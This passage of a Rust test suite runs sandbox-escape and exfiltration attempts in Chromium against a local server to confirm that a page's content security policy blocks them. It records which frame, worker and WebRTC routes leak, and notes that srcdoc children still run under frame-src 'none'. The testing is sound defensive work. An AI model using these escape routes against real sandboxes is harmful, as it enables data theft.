    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let port = listener.local_addr().expect("addr").port();
    let hits = Arc::new(Mutex::new(Vec::new()));
    let pages: Arc<Mutex<BTreeMap<String, String>>> = Arc::new(Mutex::new(BTreeMap::new()));
    let arrived = Arc::new(Notify::new());
    let seen = Arc::clone(&hits);
    let served = Arc::clone(&pages);
    let tell = Arc::clone(&arrived);
    tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener.accept().await else {
                break;
            };
            let seen = Arc::clone(&seen);
            let served = Arc::clone(&served);
            let tell = Arc::clone(&tell);
            tokio::spawn(async move {
                let mut buf = vec![0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or_default()
                    .to_string();
                let path = line.split(' ').nth(1).unwrap_or_default();
                let body = served
                    .lock()
                    .ok()
                    .and_then(|p| p.get(path).cloned())
                    .unwrap_or_else(|| "ok".to_string());
                if let Ok(mut h) = seen.lock() {
                    h.push((Instant::now(), line.clone()));
                    drop(h);
                    tell.notify_waiters();
                }
                let head = format!(
                    "HTTP/1.1 200 OK\r\ncontent-type: text/html; charset=utf-8\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
                    body.len()
                );
                let _ = s.write_all(head.as_bytes()).await;
                let _ = s.write_all(body.as_bytes()).await;
            });
        }
    });
    Server {
        port,
        hits,
        pages,
        arrived,
    }
}

/// The packets one case's UDP socket received and when the first came.
#[derive(Default)]
struct Packets {
    count: usize,
    first: Option<Instant>,
}

async fn udp(arrived: &Arc<Notify>) -> (u16, Arc<Mutex<Packets>>) {
    let sock = UdpSocket::bind("127.0.0.1:0").await.expect("bind");
    let port = sock.local_addr().expect("addr").port();
    let got = Arc::new(Mutex::new(Packets::default()));
    let seen = Arc::clone(&got);
    let tell = Arc::clone(arrived);
    tokio::spawn(async move {
        let mut buf = vec![0u8; 2048];
        while sock.recv_from(&mut buf).await.is_ok() {
            if let Ok(mut p) = seen.lock() {
                p.count += 1;
                p.first.get_or_insert_with(Instant::now);
                drop(p);
                tell.notify_waiters();
            }
        }
    });
    (port, got)
}

struct Outcome {
    packets: usize,
    requests: Vec<String>,
    report: Vec<String>,
    /// From the attack's end to its first leak, for a case that leaked after its end.
    took: Option<Duration>,
}

impl Outcome {
    fn leaked(&self) -> bool {
        self.packets > 0 || !self.requests.is_empty()
    }
}

/// What one case sent out: its requests to the server (by the `/c<tag>` path) and its packets.
struct Leaks<'a> {
    server: &'a Server,
    packets: &'a Mutex<Packets>,
    mark: String,
}

impl Leaks<'_> {
    fn requests(&self) -> Vec<(Instant, String)> {
        let (dir, line) = (format!("{}/", self.mark), format!("{} ", self.mark));
        self.server.hits.lock().map_or_else(
            |_| Vec::new(),
            |h| {
                h.iter()
                    .filter(|(_, l)| l.contains(&dir) || l.contains(&line))
                    .cloned()
                    .collect()
            },
        )
    }

    fn first(&self) -> Option<Instant> {
        let packet = self.packets.lock().ok().and_then(|p| p.first);
        let request = self.requests().first().map(|(at, _)| *at);
        packet.into_iter().chain(request).min()
    }

    /// When the first packet or request arrived, waiting up to `window` for it.
    async fn arrival(&self, window: Duration) -> Option<Instant> {
        let deadline = tokio::time::Instant::now() + window;
        loop {
            let notified = self.server.arrived.notified();
            tokio::pin!(notified);
            notified.as_mut().enable();
            if let Some(at) = self.first() {
                return Some(at);
            }
            if tokio::time::timeout_at(deadline, notified).await.is_err() {
                return self.first();
            }
        }
    }
}

/// The reports `done` ends; a page that navigates away says only its first step.
fn reports_to_wait_for(attack: &str) -> u32 {
    if NAVIGATES.contains(&attack) {
        1
    } else {
        u32::MAX
    }
}

/// Loads the case, waits for the attack to report done, then for a packet or request: until
/// one arrives, or `window` passes without one.
async fn run_case(
    chrome: &Chrome,
    server: &Server,
    panel: &str,
    v: Variant,
    attack: (&str, &str, &str),
    tag: usize,
    window: Duration,
) -> Outcome {
    let (up, packets) = udp(&server.arrived).await;
    let http = format!("http://127.0.0.1:{}/c{tag}", server.port);
    let ws = format!("ws://127.0.0.1:{}/c{tag}", server.port);
    let app = app_page(v.page, attack.1, attack.2, up, &http, &ws);
    let page = chrome.new_page().await.expect("page");
    page.goto(server.host(tag, host_page(panel, &app)))
        .await
        .expect("host page");
    let report = page
        .evaluate(format!(
            "(async () => {{ startPanel(); return await __finished({}, {}); }})()",
            reports_to_wait_for(attack.0),
            REPORT_LIMIT.as_millis()
        ))
        .await
        .ok()
        .and_then(|r| r.as_str().map(str::to_owned))
        .and_then(|s| serde_json::from_str::<Vec<String>>(&s).ok())
        .unwrap_or_default();
    let ended = Instant::now();
    let leaks = Leaks {
        server,
        packets: &packets,
        mark: format!("/c{tag}"),
    };
    let first = leaks.arrival(window).await;
    page.close().await;
    let count = packets.lock().map_or(0, |p| p.count);
    Outcome {
        packets: count,
        requests: leaks.requests().into_iter().map(|(_, l)| l).collect(),
        report,
        took: first.map(|at| at.saturating_duration_since(ended)),
    }
}

type Case = (usize, Variant, (&'static str, &'static str, &'static str));

/// Runs the cases `PARALLEL` at a time with the panel their page needs (`panels` holds the real
/// one, then the one without the outer frame's policy). A case that must leak waits long for it;
/// any other waits as long as `quiet` says for its attack.
async fn run_all(
    chrome: &Chrome,
    server: &Server,
    panels: [&String; 2],
    cases: &[&Case],
    quiet: &dyn Fn(&str) -> Duration,
) -> Vec<(usize, Outcome)> {
    futures_util::stream::iter(cases.iter().map(|&&(i, v, a)| {
        let panel = panels[usize::from(!v.outer)];
        let window = if expected_leaks(&v).contains(&a.0) {
            LEAK_LIMIT
        } else {
            quiet(a.0)
        };
        async move { (i, run_case(chrome, server, panel, v, a, i, window).await) }
    }))
    .buffer_unordered(PARALLEL)
    .collect()
    .await
}

fn chromium_or_skip() -> bool {
    if find_chromium(None).is_none() {
        assert!(
            std::env::var_os("AB_REQUIRE_CHROMIUM").is_none(),
            "AB_REQUIRE_CHROMIUM is set and no Chromium was found"
        );
        eprintln!("skipped: no Chromium binary");
        return false;
    }
    true
}

#[tokio::test(flavor = "multi_thread")]
async fn no_attack_reaches_a_host_from_the_published_page() {
    if !chromium_or_skip() {
        return;
    }
    let chrome = Chrome::launch(&ChromeConfig::default())
        .await
        .expect("Chromium");
    let server = serve().await;
    let real = panel_js();
    let from = "const OUTER_CSP = \"frame-src 'none'\";";
    assert_eq!(
        real.matches(from).count(),
        1,
        "panel.js names OUTER_CSP once"
    );
    let open = real.replace(from, "const OUTER_CSP = \"\";");
    let absent = absent_apis(&chrome, &server).await;
    for (attack, api) in &absent {
        println!("NOT APPLICABLE {attack}: this browser has no {api}");
    }
    let cases: Vec<Case> = VARIANTS
        .iter()
        .flat_map(|v| {
            ATTACKS
                .iter()
                .filter(|a| v.only.is_none_or(|o| o.contains(&a.0)))
                .filter(|a| !absent.iter().any(|(n, _)| *n == a.0))
                .map(move |a| (*v, *a))
        })
        .enumerate()
        .map(|(i, (v, a))| (i, v, a))
        .collect();
    // The controls go first, each ending when its leak arrives. An attack that does not leak in
    // another page is waited on for a multiple of what its own control took, since a leak by
    // the same route would take as long; a case that must leak waits long, at no cost.
    let (controls, others): (Vec<_>, Vec<_>) = cases
        .iter()
        .partition(|(_, v, a)| v.page == Page::Bare && expected_leaks(v).contains(&a.0));
    let panels = [&real, &open];
    let mut results = run_all(&chrome, &server, panels, &controls, &|_| LEAK_LIMIT).await;
    let quiet: BTreeMap<&str, Duration> = results
        .iter()
        .filter_map(|(i, o)| {
            o.took
                .map(|t| (cases[*i].2.0, (t * QUIET_FACTOR).max(QUIET_FLOOR)))
        })
        .collect();
    let mut longest: Vec<(&Duration, &&str)> = quiet.iter().map(|(n, d)| (d, n)).collect();
    longest.sort_by(|a, b| b.cmp(a));
    println!(
        "quiet windows: {QUIET_FLOOR:?} at least, from the controls' own times; the longest are {:?}",
        &longest[..longest.len().min(4)]
    );
    let window = |attack: &str| quiet.get(attack).copied().unwrap_or(QUIET_FLOOR);
    results.extend(run_all(&chrome, &server, panels, &others, &window).await);
    let by: BTreeMap<usize, Outcome> = results.into_iter().collect();
    let mut problems = Vec::new();
    for (i, v, (name, _, _)) in &cases {
        let o = &by[i];
        let cell = format!(
            "{:<12} {:<18} packets={:<3} requests={:<2} {}",
            v.name,
            name,
            o.packets,
            o.requests.len(),
            o.report.join(" | ")
        );
        println!("{cell}");
        let expected = expected_leaks(v);
        if o.leaked() != expected.contains(name) {
            problems.push(format!(
                "{} / {name}: packets {} requests {:?}, expected {}",
                v.name,
                o.packets,
                o.requests,
                if expected.contains(name) {
                    "a leak"
                } else {
                    "none"
                }
            ));
        }
        if v.page == Page::H2
            && REFUSED_IN_H2.contains(name)
            && !o
                .report
                .first()
                .is_some_and(|r| r.contains("NotSupportedError"))
        {
            problems.push(format!("{} / {name}: not refused: {:?}", v.name, o.report));
        }
        if v.page == Page::H2
            && *name == "redefine"
            && !(o
                .report
                .iter()
                .any(|r| r.contains("Cannot redefine property: RTCPeerConnection"))
                && o.report
                    .iter()
                    .any(|r| r.contains("Cannot redefine property: innerHTML")))
        {
            problems.push(format!(
                "{} / redefine: a removed name or a guard could be redefined: {:?}",
                v.name, o.report
            ));
        }
        // The frame getters answer null on any object, where the browser's own would throw.
        if v.page == Page::H2
            && *name == "frames"
            && ![
                "contentWindow getter: null",
                "contentDocument getter: null",
                "getSVGDocument: null",
            ]
            .iter()
            .all(|w| o.report.iter().any(|r| r == w))
        {
            problems.push(format!(
                "{} / frames: a frame getter is the browser's: {:?}",
                v.name, o.report
            ));
        }
        // A blocked navigation replaces the frame's document, so those two never report done.
        if v.page == Page::H2
            && v.outer
            && !NAVIGATES.contains(name)
            && !o.report.iter().any(|r| r == "done")
        {
            problems.push(format!(
                "h2 / {name}: the attack did not finish: {:?}",
                o.report
            ));
        }
    }
    // What `frame-src 'none'` in the app page does to each kind of child, read from the previous
    // policy's page, where inline scripts run and nothing refuses the frame.
    let before = |name: &str| {
        cases
            .iter()
            .find(|(_, v, a)| v.page == Page::Before && a.0 == name)
            .map(|(i, _, _)| by[i].report.join(" | "))
            .unwrap_or_default()
    };
    let blank = before("child-blank").contains("window.length: 1");
    let srcdoc = before("child-srcdoc").contains("child ran");
    let data = before("child-data").contains("child ran");
    let blob = before("child-blob").contains("child ran");
    println!(
        "frame-src 'none': about:blank frame made={blank}, srcdoc child ran={srcdoc}, data: child ran={data}, blob: child ran={blob}"
    );
    if (blank, srcdoc, data, blob) != (true, true, false, false) {
        problems.push("frame-src 'none' no longer behaves as recorded for about:blank, srcdoc, data: and blob: children".into());
    }
    // connect-src holds inside a worker the page was allowed to start.
    let workers = cases
        .iter()
        .find(|(_, v, a)| v.page == Page::Workers && a.0 == "worker")
        .map(|(i, _, _)| by[i].report.join(" | "))
        .unwrap_or_default();
    println!("a blob: worker under connect-src 'none': {workers}");
    if !(workers.contains("worker ran") && workers.contains("worker fetch TypeError")) {
        problems.push(format!(
            "the allowed worker did not run, or its fetch was not refused: {workers}"
        ));
    }
    let total = server.hits.lock().map_or(0, |h| h.len());
    println!("requests that reached the local server: {total}");
    let bounded = by
        .values()
        .filter(|o| o.report.iter().any(|r| r.starts_with("no signal")))
        .count();
    println!("cases with a step that waited out its bound for a signal: {bounded}");
    chrome.close().await;
    assert!(problems.is_empty(), "{}", problems.join("\n"));
}

#[tokio::test(flavor = "multi_thread")]
async fn modules_run_whole_and_in_order_after_the_page_is_parsed() {
    if !chromium_or_skip() {
        return;
    }
    let chrome = Chrome::launch(&ChromeConfig::default())
        .await
        .expect("Chromium");
    let rep = |s: &str| format!("top.postMessage({{ rep: {s} }}, '*');");
    // An inline script larger than any chunk the parser takes at once, so one copied before its
    // end tag would run cut short.
    let big = format!(
        "{}\n{}",
        "/* filler */\n".repeat(60_000),
        rep("'big whole'")
    );
    let index = format!(
        "<!doctype html><html lang=\"en\"><head><title>o</title></head><body><p>x</p><script type=\"module\">addEventListener('DOMContentLoaded', () => {{ {dcl} }}); {m1}</script><script type=\"module\">{big}</script><script type=\"module\" src=\"./small.js\"></script><script type=\"module\">{m3} addEventListener('load', () => {{ {load} }});</script></body></html>",
        dcl = rep("'DOMContentLoaded listener ran'"),
        m1 = rep("'m1 ' + document.readyState + ' ha=' + typeof ha"),
        m3 = rep("'m3 ' + document.readyState"),
        load = rep("'load after the modules'"),
    );
    let mut files = BTreeMap::new();
    files.insert("index.html".to_string(), index.into_bytes());
    files.insert("small.js".to_string(), rep("'small'").into_bytes());
    let app = compose(&files).expect("composes");
    let page = chrome.new_page().await.expect("page");
    page.set_content(host_page(&panel_js(), &app))
        .await
        .expect("content");
    let got: Vec<String> = page
        .evaluate(
            "(async () => { startPanel(); const t = Date.now(); while (Date.now() - t < 8000 && __rx.length < 5) await new Promise((r) => setTimeout(r, 50)); await new Promise((r) => setTimeout(r, 500)); return JSON.stringify(__rx); })()",
        )
        .await
        .ok()
        .and_then(|r| r.as_str().map(str::to_owned))
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default();
    page.close().await;
    chrome.close().await;
    println!("{got:?}");
    assert_eq!(
        got,
        [
            "m1 interactive ha=object",
            "big whole",
            "small",
            "m3 interactive",
            "load after the modules"
        ],
        "the modules ran whole, in page order, after DOMContentLoaded and before load"
    );
}
